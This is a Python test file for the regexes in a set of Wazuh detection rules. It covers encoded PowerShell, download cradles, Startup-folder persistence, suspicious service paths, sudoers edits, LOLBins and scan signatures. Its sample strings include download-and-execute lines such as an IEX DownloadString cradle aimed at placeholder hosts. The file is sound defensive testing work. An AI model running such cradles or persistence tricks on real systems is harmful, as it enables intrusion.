"""Unit tests for the regexes inside configs/wazuh/local_rules.xml.

Wazuh evaluates type="pcre2" fields with the PCRE2 library, so these tests
run each regex through `pcre2grep` (the same engine), not Python's `re`.

This tests the PATTERNS only. Whether the rule fires end-to-end (decoders,
parent rules, frequency counting) is tested live with wazuh-logtest and lab
simulations, recorded in detections/*/test.md.

The test strings are hand-written examples of field values, not real logs.
Windows eventchannel values contain doubled backslashes, so paths below
are written the way Wazuh sees them (C:\\\\Windows\\\\...).

Run:  pytest tests/   (needs pcre2grep: sudo apt install pcre2-utils)
"""

import shutil
import subprocess
import xml.etree.ElementTree as ET
from pathlib import Path

import pytest

RULES = Path(__file__).resolve().parent.parent / "configs" / "wazuh" / "local_rules.xml"
pytestmark = pytest.mark.skipif(shutil.which("pcre2grep") is None, reason="pcre2grep not installed")


def regex(rule_id: str, field: str) -> str:
    root = ET.parse(RULES).getroot()
    for rule in root.iter("rule"):
        if rule.get("id") == rule_id:
            for f in rule.findall("field"):
                if f.get("name") == field:
                    return f.text
    raise KeyError(f"{rule_id}/{field} not found")


def matches(pattern: str, subject: str) -> bool:
    res = subprocess.run(["pcre2grep", "-M", "-q", "-e", pattern], input=subject.encode(), check=False)
    return res.returncode == 0


PS = r"C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA"

CASES = [
    # (rule, field, subject, should_match)
    ("100120", "win.eventdata.image", PS, True),
    ("100120", "win.eventdata.image", r"C:\\Program Files\\PowerShell\\7\\pwsh.exe", True),
    ("100120", "win.eventdata.image", r"C:\\Windows\\System32\\cmd.exe", False),
    ("100120", "win.eventdata.image", r"C:\\tools\\notpowershell.exe.bak", False),

    ("100120", "win.eventdata.commandLine", f"powershell.exe -NoP -enc {B64}", True),
    ("100120", "win.eventdata.commandLine", f"powershell.exe -e {B64}", True),
    ("100120", "win.eventdata.commandLine", f"powershell.exe /EncodedCommand {B64}", True),
    ("100120", "win.eventdata.commandLine", f"POWERSHELL -ENCODEDCOMMAND {B64}", True),
    ("100120", "win.eventdata.commandLine", "powershell.exe -ExecutionPolicy Bypass -File backup.ps1", False),
    ("100120", "win.eventdata.commandLine", "powershell.exe -ep bypass -File C:\\scripts\\x.ps1", False),
    ("100120", "win.eventdata.commandLine", "powershell.exe -enc short", False),  # no real base64 payload

    ("100121", "win.eventdata.scriptBlockText", "(New-Object Net.WebClient).DownloadFile('http://x/a.exe','a.exe')", True),
    ("100121", "win.eventdata.scriptBlockText", "Invoke-WebRequest -Uri http://10.10.10.50/t.txt -OutFile t.txt", True),
    ("100121", "win.eventdata.scriptBlockText", "$r = irm https://api.example.com/status", True),
    ("100121", "win.eventdata.scriptBlockText", "Get-ChildItem C:\\Users | Sort-Object Name", False),
    ("100121", "win.eventdata.scriptBlockText", "Get-Firmware | Format-List", False),  # 'irm' inside a word

    ("100122", "win.eventdata.scriptBlockText", "IEX (New-Object Net.WebClient).DownloadString('http://x/p.ps1')", True),
    ("100122", "win.eventdata.scriptBlockText", "$c = iwr http://x/p.ps1\nInvoke-Expression $c.Content", True),
    ("100122", "win.eventdata.scriptBlockText", "Invoke-Expression 'Get-Date'", False),

    ("100131", "win.eventdata.targetFilename",
     r"C:\\Users\\abdul\\AppData\\Roaming\\Microsoft\\Windows\\Start Menu\\Programs\\Startup\\update.lnk", True),
    ("100131", "win.eventdata.targetFilename", r"C:\\Users\\abdul\\Documents\\Startup\\notes.txt", False),

    ("100132", "win.eventdata.imagePath", r"%COMSPEC% /c powershell -nop -w hidden -c calc", True),
    ("100132", "win.eventdata.imagePath", r"C:\\Users\\Public\\svc.exe", True),
    ("100132", "win.eventdata.imagePath", r"C:\\Windows\\Temp\\updater.exe", True),
    ("100132", "win.eventdata.imagePath", r'"C:\\Program Files\\VirtualBox Guest Additions\\VBoxService.exe"', False),
    ("100132", "win.eventdata.imagePath", r"C:\\Windows\\System32\\svchost.exe -k netsvcs", False),

    ("100150", "alert.signature", "ET SCAN Possible Nmap User-Agent Observed", True),
    ("100150", "alert.signature", "LOCAL SCAN possible TCP SYN port scan", True),
    ("100150", "alert.signature", "ET POLICY Python-urllib/ Suspicious User Agent", False),
    ("100150", "alert.signature", "ET INFO Barcode SCANNER firmware download", False),

    ("100142", "file", "/etc/sudoers", True),
    ("100142", "file", "/etc/sudoers.d/90-lab-user", True),
    ("100142", "file", "/home/abdul/etc/sudoers", False),

    ("100161", "win.eventdata.image", r"C:\\Windows\\System32\\certutil.exe", True),
    ("100161", "win.eventdata.image", r"C:\\Windows\\SysWOW64\\mshta.exe", True),
    ("100161", "win.eventdata.image", r"C:\\Program Files\\Mozilla Firefox\\firefox.exe", False),
]


@pytest.mark.parametrize("rule,field,subject,expected", CASES)
def test_rule_regex(rule, field, subject, expected):
    assert matches(regex(rule, field), subject) is expected


PRIVATE = ["10.10.10.10", "172.16.0.5", "172.31.255.1", "192.168.1.20", "127.0.0.1", "169.254.3.3"]
PUBLIC = ["8.8.8.8", "172.32.0.1", "172.15.9.9", "203.0.113.50", "11.0.0.1"]


@pytest.mark.parametrize("rule", ["100160", "100161"])
@pytest.mark.parametrize("ip", PRIVATE + PUBLIC)
def test_private_ip_regex_is_negated_correctly(rule, ip):
    # The field uses negate="yes": the RULE fires when the regex does NOT match,
    # i.e. when the destination is public.
    pattern = regex(rule, "win.eventdata.destinationIp")
    is_private = matches(pattern, ip)
    assert is_private is (ip in PRIVATE)
